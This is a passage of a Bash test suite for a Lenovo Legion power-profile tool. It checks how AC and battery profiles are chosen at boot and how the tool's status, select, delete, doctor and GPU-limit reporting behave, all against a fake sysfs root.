    for supply in USB0:USB:1 UCSI:Mains:1:Device JUNK:Mains:2; do
        IFS=: read -r -a parts <<<"$supply"
        mkdir -p "$POWER_SUPPLY/${parts[0]}"
        printf '%s\n' "${parts[1]}" > "$POWER_SUPPLY/${parts[0]}/type"
        printf '%s\n' "${parts[2]}" > "$POWER_SUPPLY/${parts[0]}/online"
        [[ -z "${parts[3]:-}" ]] || printf '%s\n' "${parts[3]}" > "$POWER_SUPPLY/${parts[0]}/scope"
    done
    run_cli apply balanced-plus >/dev/null 2>&1
    out="$(run_cli apply --boot 2>&1)"
    assert_contains "On battery: applying BATTERY_PROFILE 'quiet'." "$out" \
        'a USB supply, a device-scoped Mains or a junk online value counted as AC'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the ignored supplies changed the pick'

    set_ac_online 1
    out="$(run_cli apply --boot 2>&1)"
    assert_contains "On AC power: applying AC_PROFILE 'balanced-plus'." "$out" 'a Mains online beside junk did not count as AC'
}

case_power_source_unset_side_falls_back_to_active_profile() {
    local out
    set_power_source_config ACTIVE_PROFILE=balanced-plus BATTERY_PROFILE=quiet
    out="$(run_cli apply --boot 2>&1)"
    assert_contains "On AC power: no AC_PROFILE set, applying ACTIVE_PROFILE 'balanced-plus'." "$out" \
        'the boot apply on AC did not say it fell back to ACTIVE_PROFILE'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" 'the unset AC side did not apply ACTIVE_PROFILE'

    set_power_source_config ACTIVE_PROFILE=quiet AC_PROFILE=balanced-plus
    set_ac_online 0
    out="$(run_cli apply --boot 2>&1)"
    assert_contains "On battery: no BATTERY_PROFILE set, applying ACTIVE_PROFILE 'quiet'." "$out" \
        'the boot apply on battery did not say it fell back to ACTIVE_PROFILE'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the unset battery side did not apply ACTIVE_PROFILE'
}

case_power_source_unknown_warns_and_applies_active_profile() {
    local out err rc setup
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet BATTERY_PROFILE=quiet
    for setup in no-mains no-online junk-online; do
        rm -rf "${POWER_SUPPLY:?}/ADP0"
        if [[ "$setup" != no-mains ]]; then
            mkdir -p "$POWER_SUPPLY/ADP0"
            printf 'Mains\n' > "$POWER_SUPPLY/ADP0/type"
            [[ "$setup" != junk-online ]] || printf 'yes\n' > "$POWER_SUPPLY/ADP0/online"
        fi
        rc=0
        err="$(run_cli apply --boot 2>&1 >/dev/null)" || rc=$?
        assert_eq '0' "$rc" "an unknown power source ($setup) failed the boot apply"
        assert_contains "WARNING: Could not tell AC from battery under $POWER_SUPPLY; applying ACTIVE_PROFILE 'balanced-plus'." \
            "$err" "an unknown power source ($setup) did not warn"
        assert_eq '1' "$(grep -c 'Could not tell' <<<"$err")" "an unknown power source ($setup) warned more than once"
        assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" \
            "an unknown power source ($setup) did not apply ACTIVE_PROFILE"
        out="$(run_cli status --json)"
        assert_contains '"boot":{"power_source":"unknown","ac_profile":"quiet","battery_profile":"quiet","profile":"balanced-plus"}' \
            "$out" "status --json did not report the unknown source ($setup)"
    done
}

case_power_source_unusable_profile_applies_active_and_fails_naming_the_key() {
    local spec name reason out rc
    run_cli configure powerbench-1 --stapm 40 >/dev/null
    printf 'STAPM_W=999\nSLOW_W=1\nFAST_W=1\nTEMP_C=82\n' > "$PROFILES/broken.conf"
    for spec in 'missing|does not exist' 'broken|is invalid' 'powerbench-1|is a legion-powerbench scratch profile'; do
        name="${spec%%|*}" reason="${spec#*|}"
        set_power_source_config ACTIVE_PROFILE=quiet "AC_PROFILE=$name"
        run_cli apply balanced-plus >/dev/null 2>&1
        rc=0
        out="$(run_cli apply --boot 2>&1)" || rc=$?
        assert_eq '1' "$rc" "an AC_PROFILE that $reason did not fail the boot apply"
        assert_contains "WARNING: AC_PROFILE '$name' $reason; applying ACTIVE_PROFILE 'quiet' instead." "$out" \
            "an AC_PROFILE that $reason did not warn before the apply"
        assert_eq "ERROR: AC_PROFILE '$name' in $ETC/config.conf $reason, so 'quiet' was applied as a fallback. Fix or remove it with 'sudoedit $ETC/config.conf'." \
            "$(tail -n1 <<<"$out")" "an AC_PROFILE that $reason did not end naming the key"
        assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" "an AC_PROFILE that $reason left the limits unheld"
        assert_file_contains 'RESULT=ok' "$STATE/last-apply.env" "the fallback for an AC_PROFILE that $reason did not complete"
    done

    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    set_power_source_config BATTERY_PROFILE=missing
    set_ac_online 0
    rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'a missing BATTERY_PROFILE with no ACTIVE_PROFILE did not fail'
    assert_contains 'sets no ACTIVE_PROFILE' "$out" 'the ACTIVE_PROFILE fallback rule was skipped'
    assert_eq "ERROR: BATTERY_PROFILE 'missing' in $ETC/config.conf does not exist, so 'balanced' was applied as a fallback. Fix or remove it with 'sudoedit $ETC/config.conf'." \
        "$(tail -n1 <<<"$out")" 'with both fallbacks, the error did not name the source key'
    assert_file_contains 'PROFILE=balanced' "$STATE/last-apply.env" 'both fallbacks did not apply balanced'
}

case_power_source_explicit_apply_ignores_the_source() {
    local out
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=balanced-plus BATTERY_PROFILE=balanced-plus
    out="$(run_cli apply quiet 2>&1)"
    refute_contains 'On AC' "$out" 'an explicit apply talked about the power source'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'an explicit apply took the power source profile'
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=missing
    assert_exit 0 'an explicit apply failed over a missing AC_PROFILE' run_cli apply quiet
}

case_power_source_select_keeps_both_keys_and_prints_the_notes() {
    local out
    set_power_source_config ACTIVE_PROFILE=balanced-plus '# dropped' 'BATTERY_PROFILE = quiet' REAPPLY_ON=ac,resume AC_PROFILE=balanced-plus
    out="$(run_cli select quiet)"
    assert_eq "$(printf '%s\n' "Selected 'quiet' as the active boot profile." \
        "AC_PROFILE 'balanced-plus' still applies on AC power." "BATTERY_PROFILE 'quiet' still applies on battery.")" \
        "$out" 'select did not print the per-source notes after its success line'
    assert_eq "$(printf '%s\n' '# Active profile selected by legion-powerctl' ACTIVE_PROFILE=quiet \
        AC_PROFILE=balanced-plus BATTERY_PROFILE=quiet REAPPLY_ON=resume,ac)" \
        "$(<"$ETC/config.conf")" 'select did not keep the per-source keys in the fixed order'

    out="$(run_cli configure fresh --stapm 40 --select)"
    assert_contains "AC_PROFILE 'balanced-plus' still applies on AC power." "$out" 'configure --select did not print the AC note'
    assert_contains "BATTERY_PROFILE 'quiet' still applies on battery." "$out" 'configure --select did not print the battery note'
    assert_file_contains 'AC_PROFILE=balanced-plus' "$ETC/config.conf" 'configure --select dropped AC_PROFILE'

    printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=balanced-plus\n' > "$ETC/config.conf"
    out="$(run_cli select quiet)"
    assert_eq "Selected 'quiet' as the active boot profile." "$out" 'select without the keys printed a note'
    assert_eq "$(printf '# Active profile selected by legion-powerctl\nACTIVE_PROFILE=quiet\nx')" \
        "$(cat "$ETC/config.conf"; printf x)" 'a config with only ACTIVE_PROFILE did not round-trip byte for byte'
}

case_power_source_select_over_a_damaged_file_rewrites_and_warns() {
    local out rc=0
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet BOGUS=1 BATTERY_PROFILE=../x REAPPLY_ON=resume
    out="$(run_cli select balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" "select refused a damaged config.conf: $out"
    assert_contains "WARNING: $ETC/config.conf could not be read, so only ACTIVE_PROFILE and the valid optional keys were kept: $ETC/config.conf:3: unknown key 'BOGUS'" \
        "$out" 'select over a damaged file did not warn with the first error'
    assert_eq "$(printf '%s\n' '# Active profile selected by legion-powerctl' ACTIVE_PROFILE=balanced-plus \
        AC_PROFILE=quiet REAPPLY_ON=resume)" "$(<"$ETC/config.conf")" \
        'select over a damaged file did not keep exactly the valid optional keys'
    assert_contains "AC_PROFILE 'quiet' still applies on AC power." "$out" 'the kept AC_PROFILE was not noted'
    refute_contains 'BATTERY_PROFILE' "$out" 'the dropped BATTERY_PROFILE was noted'

    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet AC_PROFILE=balanced-plus
    out="$(run_cli select quiet 2>&1)"
    assert_contains "could not be read, so only ACTIVE_PROFILE and the valid optional keys were kept: $ETC/config.conf:3: duplicate key 'AC_PROFILE' (first set on line 2)" \
        "$out" 'select over a duplicate key did not warn'
    assert_eq "$(printf '%s\n' '# Active profile selected by legion-powerctl' ACTIVE_PROFILE=quiet AC_PROFILE=quiet)" \
        "$(<"$ETC/config.conf")" 'select over a duplicate key did not keep the first line'
    out="$(run_cli select balanced-plus 2>&1)"
    refute_contains 'could not be read' "$out" 'select warned over the file it had just repaired'
}

case_power_source_delete_refuses_without_force_and_clears_with_it() {
    local out rc before
    run_cli configure travel --stapm 30 --slow 35 --fast 40 >/dev/null
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet BATTERY_PROFILE=travel
    before="$(md5sum < "$ETC/config.conf")"
    rc=0
    out="$(run_cli delete quiet 2>&1)" || rc=$?
    assert_eq '1' "$rc" 'delete removed the AC_PROFILE without --force'
    assert_contains "ERROR: 'quiet' is the AC_PROFILE in $ETC/config.conf. Remove it there first or use --force." \
        "$out" 'delete of the AC_PROFILE was refused for another reason'
    assert_eq "$before" "$(md5sum < "$ETC/config.conf")" 'a refused delete changed config.conf'
    [[ -e "$PROFILES/quiet.conf" ]] || assert_eq present absent 'a refused delete removed the profile'
    assert_contains "'travel' is the BATTERY_PROFILE in $ETC/config.conf" "$(run_cli delete travel 2>&1 || true)" \
        'delete of the BATTERY_PROFILE was not refused'

    out="$(run_cli delete quiet --force)"
    assert_contains "'quiet' was the AC_PROFILE; on AC power, boot now uses ACTIVE_PROFILE 'balanced-plus'." \
        "$out" 'a forced delete did not say what AC power boots now'
    assert_eq "$(printf '%s\n' '# Active profile selected by legion-powerctl' ACTIVE_PROFILE=balanced-plus BATTERY_PROFILE=travel)" \
        "$(<"$ETC/config.conf")" 'a forced delete did not clear exactly AC_PROFILE'
    [[ ! -e "$PROFILES/quiet.conf" ]] || assert_eq absent present 'a forced delete kept the profile'

    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    set_power_source_config ACTIVE_PROFILE=travel BATTERY_PROFILE=travel
    out="$(run_cli delete travel --force)"
    assert_contains "'travel' was the boot profile; boot now uses 'balanced'." "$out" 'the ACTIVE_PROFILE path changed'
    assert_contains "'travel' was the BATTERY_PROFILE; on battery, boot now uses ACTIVE_PROFILE 'balanced'." \
        "$out" 'a forced delete of the active and battery profile did not clear both'
    assert_eq "$(printf '%s\n' '# Active profile selected by legion-powerctl' ACTIVE_PROFILE=balanced)" \
        "$(<"$ETC/config.conf")" 'a forced delete of the active and battery profile left a key'

    set_power_source_config '# by hand' AC_PROFILE=quiet BATTERY_PROFILE=balanced-plus
    run_cli configure quiet --stapm 45 --slow 50 --fast 60 >/dev/null
    out="$(run_cli delete quiet --force)"
    assert_contains "'quiet' was the AC_PROFILE; on AC power, boot now uses ACTIVE_PROFILE 'balanced'." \
        "$out" 'a forced delete with no ACTIVE_PROFILE did not say what AC power boots now'
    assert_eq "$(printf '%s\n' '# by hand' BATTERY_PROFILE=balanced-plus)" "$(<"$ETC/config.conf")" \
        'a forced delete with no ACTIVE_PROFILE wrote one or dropped another line'
}

case_power_source_status_reports_the_boot_object_and_lines() {
    local text json
    text="$(run_cli status)"
    refute_contains 'On AC:' "$text" 'status printed per-source lines with no key set'
    refute_contains 'Power source:' "$text" 'status printed the power source with no key set'
    json="$(run_cli status --json)"
    python3 -c '
import json, sys
doc = json.loads(sys.argv[1])
keys = list(doc)
assert doc["schema_version"] == 1, doc["schema_version"]
assert keys.index("boot") == keys.index("active_profile") + 1, keys
assert doc["boot"] == {"power_source": "ac", "ac_profile": None, "battery_profile": None,
                       "profile": "balanced-plus"}, doc["boot"]
' "$json" || assert_eq 'the default boot object' 'something else' 'status --json misreported boot'

    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet
    text="$(run_cli status)"
    assert_eq "$(printf '%s\n' 'Active profile:  balanced-plus' 'On AC:           quiet' \
        'On battery:      balanced-plus (ACTIVE_PROFILE)' 'Power source:    AC')" \
        "$(grep -A3 '^Active profile:' <<<"$text")" 'status did not print the per-source lines after Active profile'
    assert_contains '"boot":{"power_source":"ac","ac_profile":"quiet","battery_profile":null,"profile":"quiet"}' \
        "$(run_cli status --json)" 'status --json did not resolve AC_PROFILE on AC'

    set_power_source_config ACTIVE_PROFILE=balanced-plus BATTERY_PROFILE=missing
    set_ac_online 0
    text="$(run_cli status)"
    assert_contains 'On AC:           balanced-plus (ACTIVE_PROFILE)' "$text" 'status did not show the unset AC side'
    assert_contains 'On battery:      missing' "$text" 'status did not show BATTERY_PROFILE'
    assert_contains 'Power source:    battery' "$text" 'status did not say battery'
    assert_contains '"boot":{"power_source":"battery","ac_profile":null,"battery_profile":"missing","profile":"missing"}' \
        "$(run_cli status --json)" 'status --json resolved past a missing profile'
    rm -rf "${POWER_SUPPLY:?}/ADP0"
    assert_contains 'Power source:    unknown' "$(run_cli status)" 'status did not say the source is unknown'
}

case_power_source_doctor_rows_and_limits_follow_the_ac_profile() {
    local report baseline rc
    report="$(run_cli doctor)"
    baseline="$(sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p' <<<"$report")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    refute_contains 'Power-source' "$report" 'doctor printed Power-source with no key set'

    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet
    run_cli apply --boot >/dev/null 2>&1
    report="$(run_cli doctor)"
    assert_doctor_line OK Power-source "AC power; boot applies 'quiet' (AC_PROFILE)" "$report" \
        'doctor did not say AC boots AC_PROFILE'
    assert_doctor_line OK Limits 'in force: 45/50/60 W, 78 C' "$report" \
        'doctor judged the limits against ACTIVE_PROFILE while AC_PROFILE is in force'
    assert_contains "Doctor result: 0 failure(s), $baseline warning(s)." "$report" 'the AC row changed the counts'
    assert_eq 'Profile Power-source Limits' \
        "$(sed -n 's/^\(OK\|WARN\|FAIL\) *\(Profile\|Power-source\|Limits\) .*/\2/p' <<<"$report" | tr '\n' ' ' | sed 's/ $//')" \
        'the Power-source row is not between Profile and Limits'

    set_ac_online 0
    report="$(run_cli doctor || true)"
    assert_doctor_line OK Power-source "battery; boot applies 'balanced-plus' (ACTIVE_PROFILE)" "$report" \
        'doctor did not say battery boots ACTIVE_PROFILE'
    assert_doctor_line FAIL Limits 'STAPM wanted 70' "$report" 'doctor did not judge battery against ACTIVE_PROFILE'
    set_power_source_config ACTIVE_PROFILE=balanced-plus BATTERY_PROFILE=quiet
    assert_doctor_line OK Power-source "battery; boot applies 'quiet' (BATTERY_PROFILE)" "$(run_cli doctor)" \
        'doctor did not say battery boots BATTERY_PROFILE'

    rm -rf "${POWER_SUPPLY:?}/ADP0"
    run_cli apply balanced-plus >/dev/null 2>&1
    report="$(run_cli doctor)"
    assert_doctor_line WARN Power-source "could not tell AC from battery; boot applies 'balanced-plus' (ACTIVE_PROFILE)" \
        "$report" 'doctor did not warn on an unknown source'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'the unknown source was not one warning'

    mkdir -p "$POWER_SUPPLY/ADP0"
    printf 'Mains\n' > "$POWER_SUPPLY/ADP0/type"
    set_ac_online 1
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=balanced-plus BATTERY_PROFILE=missing
    rc=0
    report="$(run_cli doctor)" || rc=$?
    assert_eq '1' "$rc" 'a missing BATTERY_PROFILE did not fail doctor while on AC'
    assert_eq "$(printf '%s\n' \
        "FAIL  Power-source             BATTERY_PROFILE 'missing' does not exist; on battery boot falls back to 'balanced-plus' and the boot unit reports a failure" \
        "OK    Power-source             AC power; boot applies 'balanced-plus' (AC_PROFILE)")" \
        "$(grep 'Power-source' <<<"$report")" 'doctor did not fail the bad key and still report the AC pick'
    assert_contains "Doctor result: 1 failure(s), $baseline warning(s)." "$report" 'the bad key was not one failure'

    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=missing
    report="$(run_cli doctor || true)"
    assert_eq "FAIL  Power-source             AC_PROFILE 'missing' does not exist; on AC power boot falls back to 'balanced-plus' and the boot unit reports a failure" \
        "$(grep 'Power-source' <<<"$report")" 'doctor reported an AC pick that cannot boot as OK'
    assert_doctor_line OK Limits 'in force: 70/75/85 W, 72 C' "$report" \
        'doctor did not judge the limits against the fallback'
}

case_power_source_enable_reads_back_the_ac_profile() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RESTART_APPLIES="$FAKE_CLI")
    local out rc=0
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet
    out="$(run_cli enable 2>&1)" || rc=$?
    assert_eq '0' "$rc" "enable failed although the restart applied AC_PROFILE: $out"
    assert_doctor_line WARN Limits 'STAPM wanted 45' "$out" 'enable ran doctor against another profile'
    assert_eq 'legion-powerctl.service is enabled and the active profile was applied.' "$(tail -n1 <<<"$out")" \
        'enable did not read back the AC profile the restart applied'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the restart did not apply AC_PROFILE'

    run_cli apply balanced-plus >/dev/null 2>&1
    rc=0
    out="$(run_cli enable --force 2>&1)" || rc=$?
    assert_eq '0' "$rc" "enable --force failed although the restart applied AC_PROFILE: $out"
    refute_contains 'Doctor result' "$out" 'enable --force ran doctor'
    assert_eq 'legion-powerctl.service is enabled and the active profile was applied.' "$(tail -n1 <<<"$out")" \
        'enable --force did not read back the AC profile the restart applied'
}

case_power_source_event_rereads_the_keys_under_the_lock() {
    local out rc=0 holder pid
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet BATTERY_PROFILE=quiet REAPPLY_ON=resume,ac
    holder="$FAKE_ROOT_DIR/drop-ac.held"
    # shellcheck disable=SC2016
    flock -n "$STATE/power-v2.lock" bash -c ': > "$1"; sleep 1; printf "ACTIVE_PROFILE=balanced-plus\nBATTERY_PROFILE=quiet\nREAPPLY_ON=resume,ac\n" > "$2"' \
        _ "$holder" "$ETC/config.conf" &
    pid=$!
    for _ in $(seq 100); do [[ -e "$holder" ]] && break; sleep 0.05; done
    [[ -e "$holder" ]] || assert_eq 'held' 'never' 'the background holder never took the lock'
    out="$(LEGION_POWERCTL_EVENT_LOCK_WAIT_S=10 run_cli apply --event ac 2>&1)" || rc=$?
    wait "$pid" || true
    assert_eq '0' "$rc" "a reapply whose AC_PROFILE was removed while it waited failed: $out"
    assert_contains "On AC power: no AC_PROFILE set, applying ACTIVE_PROFILE 'balanced-plus'." "$out" \
        'a reapply kept the AC_PROFILE it read before the lock'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" 'a reapply applied a removed AC_PROFILE'
    assert_file_contains 'TRIGGER=ac' "$STATE/last-apply.env" 'the reapply that waited did not apply'
}

case_power_source_neither_key_set_prints_nothing_new() {
    local out setup
    for setup in ac battery unknown; do
        case "$setup" in
            battery) set_ac_online 0 ;;
            unknown) rm -rf "${POWER_SUPPLY:?}/ADP0" ;;
        esac
        out="$(run_cli apply --boot 2>&1)"
        refute_contains 'On AC' "$out" "apply --boot ($setup) talked about AC without a key"
        refute_contains 'On battery' "$out" "apply --boot ($setup) talked about battery without a key"
        refute_contains 'Could not tell' "$out" "apply --boot ($setup) warned about the source without a key"
        assert_eq "Boot apply: profile 'balanced-plus'" "$(head -n1 <<<"$out")" "apply --boot ($setup) changed its first line"
        out="$(run_cli doctor || true)"
        refute_contains 'Power-source' "$out" "doctor ($setup) printed Power-source without a key"
    done
    assert_eq "Selected 'quiet' as the active boot profile." "$(run_cli select quiet)" 'select without a key printed a note'
}

case_power_source_doctor_judges_gpu_limits_and_the_profile_row_by_the_boot_target() {
    local report rc=0 out silent
    run_cli configure gpu --stapm 50 --slow 55 --fast 60 --temp 80 \
        --gpu-power-limit 150 --gpu-clock-max 1800 >/dev/null
    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=gpu
    run_cli apply --boot >/dev/null 2>&1
    assert_file_contains 'PROFILE=gpu' "$STATE/last-apply.env" 'the boot apply on AC did not apply the GPU AC_PROFILE'
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "doctor failed with a GPU AC_PROFILE in force: $report"
    assert_doctor_line OK GPU-limits 'in force: 150 W power limit, 1800 MHz clock cap accepted by the driver' "$report" \
        'doctor judged the GPU limits against ACTIVE_PROFILE while AC_PROFILE is in force'
    assert_doctor_line OK Limits 'in force: 50/55/60 W, 80 C' "$report" 'doctor judged Limits against another profile'
    assert_contains 'Doctor result: 0 failure(s)' "$report" 'a GPU AC_PROFILE in force was counted as a failure'

    set_ac_online 0
    assert_doctor_line WARN GPU-limits \
        "150 W power limit, 1800 MHz clock cap is still set by an earlier apply; applying 'balanced-plus' restores the driver defaults" \
        "$(run_cli doctor || true)" 'on battery doctor did not judge the GPU limits against ACTIVE_PROFILE'

    set_ac_online 1
    silent="$FAKE_ROOT_DIR/silent-nvidia-smi"
    cat > "$silent" <<EOF_FAKE
#!/usr/bin/env bash
[[ " \$* " != *" -lgc "* ]] || { printf 'All done.\n'; exit 0; }
exec $(printf '%q' "$FAKEBIN/nvidia-smi") "\$@"
EOF_FAKE
    chmod +x "$silent"
    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_NVIDIA_SMI_BIN="$silent")
    run_cli apply --boot >/dev/null 2>&1 || true
    LEGION_TEST_ENV=()
    assert_file_contains 'GPU_CLOCK_APPLIED=no' "$STATE/last-apply.env" 'the silent -lgc was not recorded as unconfirmed'
    assert_file_contains 'PROFILE=gpu' "$STATE/last-apply.env" 'the unconfirmed boot apply recorded another profile'
    rc=0
    report="$(run_cli doctor)" || rc=$?
    assert_eq '1' "$rc" 'an unconfirmed clock cap of the AC_PROFILE did not fail doctor'
    assert_doctor_line FAIL GPU-limits 'nvidia-smi did not confirm the GPU clock cap' "$report" \
        'doctor did not read the record of the AC_PROFILE it judged'

    LEGION_TEST_ENV=(LEGION_FAKE_GPU_PL_UNSUPPORTED=1)
    run_cli apply --boot >/dev/null 2>&1 || true
    LEGION_TEST_ENV=()
    assert_file_contains 'GPU_POWER_APPLIED=unsupported' "$STATE/last-apply.env" 'the unsupported -pl was not recorded'
    assert_doctor_line WARN GPU-limits \
        'the driver does not allow changing the power limit on this GPU; GPU_POWER_LIMIT is skipped' \
        "$(run_cli doctor || true)" 'doctor did not read the unsupported record of the AC_PROFILE it judged'

    set_power_source_config ACTIVE_PROFILE=balanced-plus AC_PROFILE=quiet
    run_cli apply --boot >/dev/null 2>&1
    assert_doctor_line OK GPU-limits 'untouched: the boot profile sets no GPU limit' "$(run_cli doctor)" \
        'the GPU-limits row did not name the boot profile it judged'
    set_power_source_config ACTIVE_PROFILE=quiet
    assert_doctor_line OK GPU-limits 'untouched: the active profile sets no GPU limit' "$(run_cli doctor)" \
        'the GPU-limits row changed its wording with no key set'

    cp "$ROOT_DIR/profiles/balanced.conf" "$PROFILES/balanced.conf"
    set_power_source_config AC_PROFILE=quiet BATTERY_PROFILE=quiet
    rc=0
    out="$(run_cli apply --boot 2>&1)" || rc=$?
    assert_eq '0' "$rc" "the boot apply failed although AC_PROFILE is usable: $out"
    assert_doctor_line WARN Profile \
        "sets no ACTIVE_PROFILE; when the power source is unknown or its key is unset or unusable, boot falls back to balanced and the boot unit reports a failure" \
        "$(run_cli doctor || true)" 'doctor said boot fails although the power source picks a usable profile'
    set_power_source_config ACTIVE_PROFILE=powerbench-x AC_PROFILE=quiet
    assert_doctor_line WARN Profile \
        "names the scratch profile 'powerbench-x'; when the power source is unknown or its key is unset or unusable, boot falls back to balanced" \
        "$(run_cli doctor || true)" 'doctor said a scratch ACTIVE_PROFILE always fails boot although AC_PROFILE is usable'
}

run_case case_power_source_keys_parse_strictly_and_empty_means_unset \
    'AC_PROFILE and BATTERY_PROFILE refuse a duplicate with its line and a bad name naming the key; empty means unset'
run_case case_power_source_boot_apply_on_ac_picks_ac_profile \
    'on AC, the boot apply and the ac reapply take AC_PROFILE and say so'
run_case case_power_source_on_battery_picks_battery_profile \
    'on battery the boot apply takes BATTERY_PROFILE; USB, device-scoped and junk supplies are ignored'
run_case case_power_source_unset_side_falls_back_to_active_profile \
    'the source whose key is unset applies ACTIVE_PROFILE and says so'
run_case case_power_source_unknown_warns_and_applies_active_profile \
    'no Mains supply or no readable online warns once, applies ACTIVE_PROFILE and exits 0'
run_case case_power_source_unusable_profile_applies_active_and_fails_naming_the_key \
    'a missing, invalid or scratch source profile applies ACTIVE_PROFILE, then exits 1 naming the key'
run_case case_power_source_explicit_apply_ignores_the_source \
    'apply PROFILE ignores the power source and its keys'
run_case case_power_source_select_keeps_both_keys_and_prints_the_notes \
    'select and configure --select keep both keys in a fixed order and note them; a plain config round-trips'
run_case case_power_source_select_over_a_damaged_file_rewrites_and_warns \
    'select over a config.conf that does not parse rewrites it, keeps the valid optional keys and warns'
run_case case_power_source_delete_refuses_without_force_and_clears_with_it \
    'delete refuses the AC or battery profile without --force and clears the key with it'
run_case case_power_source_status_reports_the_boot_object_and_lines \
    'status --json always has the boot object after active_profile; status prints the source lines only with a key'
run_case case_power_source_doctor_rows_and_limits_follow_the_ac_profile \
    'doctor reports Power-source OK, WARN and FAIL and judges Limits against the profile the source picks'
run_case case_power_source_enable_reads_back_the_ac_profile \
    'enable reads the limits back against the AC profile the restart applied'
run_case case_power_source_event_rereads_the_keys_under_the_lock \
    'an ac reapply reads AC_PROFILE and BATTERY_PROFILE again once it holds the lock'
run_case case_power_source_neither_key_set_prints_nothing_new \
    'with neither key set, apply --boot, doctor and select print nothing about the power source'
run_case case_power_source_doctor_judges_gpu_limits_and_the_profile_row_by_the_boot_target \
    'doctor judges GPU-limits against the profile the source picks and words the Profile warning for it'

PLATFORM_DEFAULT='{"profile":"balanced","choices":["low-power","balanced","performance","custom"],"bios_version":"SMCN19WW","bios_date":"06/18/2025","charger":{"source":"mains","watts":null},"dgpu_outputs":[{"connector":"DP-1","status":"disconnected"},{"connector":"HDMI-A-1","status":"disconnected"}]}'
PLATFORM_OUTPUTS_TAIL='last known states, read without waking the GPU'

# Checks that platform is the last key of a status --json document, then python3
# expressions over `platform`, one per argument after the message; each must be true.
assert_platform() {
    local json="$1" message="$2"
    shift 2
    python3 -c '
import json, sys
document = sys.argv[1]
assert document.count("\n") == 0, "status --json is not one line"
doc = json.loads(document)
assert list(doc)[-1] == "platform", list(doc)
platform = doc["platform"]
for check in sys.argv[2:]:
    assert eval(check), f"{check} is false for {platform!r}"
' "$json" "$@" || { printf 'FAIL: %s\n' "$message" >&2; exit 1; }
}

doctor_warnings_of() {
    sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p' <<<"$1"
}

# File list and checksums of each directory, or that it is absent.
platform_digest() {
    local dir
    for dir in "$@"; do
        if [[ -e "$dir" ]]; then
            find "$dir" -print | sort
            find "$dir" -type f -print0 | sort -z | xargs -0 -r md5sum
        else
            printf '%s absent\n' "$dir"
        fi
    done
}

case_platform_rows_and_json_in_the_default_root() {
    local report rc=0 json text
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "doctor failed in the default fake root: $report"
    assert_doctor_line OK GPU-services \
        'nvidia-powerd active (enabled), nvidia-persistenced inactive (enabled), persistence mode disabled' \
        "$report" 'an active, enabled nvidia-powerd changed the GPU-services row'
    refute_contains 'nvidia-powerd is' "$(grep -E '^(OK|WARN) +GPU-services ' <<<"$report")" \
        'an active, enabled nvidia-powerd got a fix'
    assert_doctor_line OK GPU-power-limit \
        'enforced 175 W, requested 175 W, default 80 W, range 5-175 W, drawing 140.5 W; changing it: untested, this check never writes' \
        "$report" 'an enforced limit above the default changed the GPU-power-limit row'
    refute_contains 'below the default' "$(grep -E '^(OK|WARN) +GPU-power-limit ' <<<"$report")" \
        'an enforced limit above the default got the below-default hint'
    assert_doctor_line OK GPU-outputs \
        "NVIDIA card0: DP-1 disconnected, HDMI-A-1 disconnected; AMD card1: DP-2 disconnected, eDP-1 connected; $PLATFORM_OUTPUTS_TAIL" \
        "$report" 'doctor did not list the outputs of each card'
    assert_doctor_line OK Platform-profile \
        "balanced (lenovo-wmi-gamezone; choices: low-power balanced performance custom); manual power and fan settings take effect only in custom, so the firmware's own limits for balanced apply" \
        "$report" 'doctor did not report the platform profile of the gamezone handler'
    assert_doctor_line OK BIOS 'SMCN19WW (06/18/2025); no apply in this boot has recorded it' "$report" \
        'doctor did not report the BIOS against a record without it'
    assert_doctor_line OK Charger "AC adapter online (Mains); no USB-C supply online; sysfs does not report the adapter's watts" \
        "$report" 'doctor did not report the AC adapter'
    assert_doctor_line OK Fans 'legion_hwmon: fan1 3000 rpm, fan2 3000 rpm' "$report" 'doctor did not report the fans'
    assert_eq 'GPU-mode GPU-outputs GPU-firmware GPU-limits Platform-profile BIOS Charger Fans Charge-mode systemd' \
        "$(sed -n 's/^\(OK\|WARN\|FAIL\) *\([^ ]*\) .*/\2/p' <<<"$report" | grep -A9 '^GPU-mode$' | tr '\n' ' ' | sed 's/ $//')" \
        'GPU-outputs is not after GPU-mode, or the platform rows are not between GPU-limits and systemd'

    json="$(run_cli status --json)"
